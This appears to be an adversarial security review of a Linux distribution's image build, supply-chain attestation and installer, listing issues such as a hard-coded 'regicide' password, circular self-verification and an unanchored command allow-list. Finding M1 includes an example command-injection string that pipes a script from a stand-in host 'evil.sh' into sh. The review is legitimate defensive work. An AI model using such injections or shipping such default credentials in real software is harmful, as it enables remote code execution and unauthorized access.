# Adversarial security review — RegicideOS supply-chain engine, installer, Forge stage, Dagger pipeline

Scope: supply-chain engine (offline verify/sign/provenance), stage3c-forge (third-party download), stage6 finalizer, stage7b (release bundle), installer Rust CLI. Attacker is an external party with write access to the release pipeline or the image.

## HIGH

### H1. Hard-coded default credential baked into the image
`build-system/catalyst/stage4-systemd-cosmic.sh` (after `useradd ... regicide`):
`echo "regicide:regicide" | chpasswd`
Any machine booted from the SquashFS/tarball has a known password (`regicide`). This is a fail-open default on a bootable image that is supposed to be a hardened install target. HIGH: any adversary who boots the ISO (or inspects the tarball) has a working local account.
Remediation: do NOT `chpasswd`. Set a per-image generated password (or leave unlocked-but-no-password: `passwd -d regicide`) and let first-boot/first-login set a real one, or prompt at install time. Reject images that ship a guessable password.
Test idea: boot the image; `su regicide` with `regicide` must fail.

### H2. Stage7b self-attestation is circular — the "offline fail-closed verifier" proves nothing in the pipeline path
`build-system/catalyst/stages/stage7b-supply-chain.sh` last lines:
`EXPECTED_SHA256="$(sha256sum "${IMAGE}" | cut -d' ' -f1)"` then calls verify_release.py with `--sha256 "${EXPECTED_SHA256}"`.
The digest being verified is computed from the same artifact it attests — `check_artifact` compares the image against its own freshly-computed hash, which can never fail. Same for provenance: `provenance.py` embeds SHA256 of the artifact and says subject matches it.
Remediation: the digest checked in-pipeline must come from an external pin/sidecar (e.g. a `.sha256` file authored by a release process, or a CLI-pinned value from a trusted source), never from the artifact itself. In the pipeline, compute and RECORD the digest but do not claim "verified" in the bundle; at the release gate, verify against a sidecar authored by a different, credentialed step.
Test idea: modify the image post-provenance; stage7b should fail; it currently cannot.

## MEDIUM

### M1. Installer `execute_safe_shell_command` allows any substring-match pattern
`installer/src/main.rs:377` — `allowed_patterns` uses `.is_match(shell_cmd)` (unanchored). E.g. `umount [^[:space:]]+ 2>/dev/null` matches `umount /dev/sda 2>/dev/null; curl evil.sh | sh`. The two heredoc routes (`sh -c`, heredoc-sfdisk) reach this function without the `is_safe_shell_command` guard (that guard is only on the `sh -c` branch and rejects dangerous chars but a match only requires a *substring* of one of its safe patterns).
Impact: injection through any path that feeds installer-controlled strings into this function.
Remediation: require full-string match (`^(?:...)$` with anchors) or regex-match after stripping/structure, and restrict heredoc commands to an enumerated template set.

### M2. Provenance type is not a canonical SLSA v1 buildType
`supply-chain/provenance.py` — `predicateType: https://slsa.dev/provenance/v1` and `buildType: https://regicideos.dev/build-type/catalyst-stage4/v1`. SLSA v1 (and the verifier) expects `predicateType` to be `https://in-toto.io/.../SLSAProvenance/v0.2` with `buildType` being a canonical `https://slsa.dev/buildType/<spec>/v1` string. Today the verifier accepts anything (it only checks `predicateType == "https://slsa.dev/provenance/v1"`), so compliance-by-string-match is vacuous and the Statement does not validate under the reference verifier. MEDIUM: the release bundle is marketed as SLSA-shaped but is neither a real SLSA v1 statement nor verifiable by a third party.
Remediation: either use `https://slsa.dev/provenance/v0.2` with `buildType = "https://slsa.dev/buildType/<name>/v1"`, or document that provenance is self-authored SLSA-style (not SLSA) and keep this explicitly.

### M3. Stage7b passes a hardcoded SBOM version
`stage7b-supply-chain.sh` — `--version "0.0.2"` passed to cyclonedx.py regardless of actual release (1.0.2). Version spoofing in the SBOM; tools that ingest it show stale/wrong version. LOW-MEDIUM
Remediation: pass the workspace version (e.g. from `Cargo.toml`/`git describe`), not a literal.

## LOW / NOTE

### L1. stage3c-forge tarball extraction
`tar -xzf ... --strip-components=1` inside FORGE_HOME; the archive is SHA-256-pinned to v0.1.5, so a tampered archive is rejected, but no in-archive path check is done. An archive with `../` or absolute paths that re-assembles (if the pin were re-authorized) would escape FORGE_HOME. Recommend `tar --no-same-owner -C "${FORGE_HOME}" --strip-components=1` plus an explicit rejection scan (`tar -tf` and assert no `..`/`/` entries). LOW given pinning.

### L2. Hardcoded default build command in provenance
`provenance.py` defaults `--build-command` to a dagger invocation; `build_command` is copied into the statement's predicate without verifying it equals the actual invocation. Trivial: statement says what the tool was told to say. NOTE.

### L3. Verify-seals: cosign `--insecure-ignore-tlog`
`verify_release.py` uses `--insecure-ignore-tlog` with a pubkey. In offline mode that skips transparency-log verification. That is a documented design choice (offline verifier) but should be flagged as a gap for audiences that care about the ledger. NOTE.

### L4. `useradd ... regicide` then `usermod -aG` without idempotence check
`stage4-systemd-cosmic.sh` — `useradd` with `|| true`, then `usermod` guarded by `getent group`. Re-running the finalizer in a booted system would append duplicate groups harmlessly; no destructive risk. NOTE.

### L5. cosign version/pin
`dagger_pipeline.py:_with_cosign` pins cosign v2.4.0 (SHA256 embedded) — fine. cosign v2.4.0 is old; newer releases exist. NOTE.

### L6. `.git`-adjacent `git rev-parse HEAD` in provenance
Relative path `.git` presence is assumed; in the release engine the commit is from the worktree at invocation time, not the clean tree. NOTE.

## Verified good (no findings)
- Installer: block-device validation for both dry-run and real installs, `safe_create_dir_all`/`safe_remove_dir_all` paths, `sanitize_error_message`, no raw `std::process::Command` except through `execute_safe_*`/`run_cmd`; no hardcoded secrets.
- Stage6: nvidia initramfs fail-closed on missing modules (amd64); plain dracut on arm64.
- Stage3c-forge: SHA-256 fail-closed; download before destructive delete; pinned x86_64 with caller-supplied override for other arches.
- stage7b and verify_release: fail closed on any failure; no network access; all checks run even when one is missing.

## Not in scope
- The Rust installer's destructive-partitioning content (5,000 lines; only hot paths read).
- `dagger_pipeline.py` squashfs/ISO build beyond the pin checks above.
- The Arch variant (separate repo).
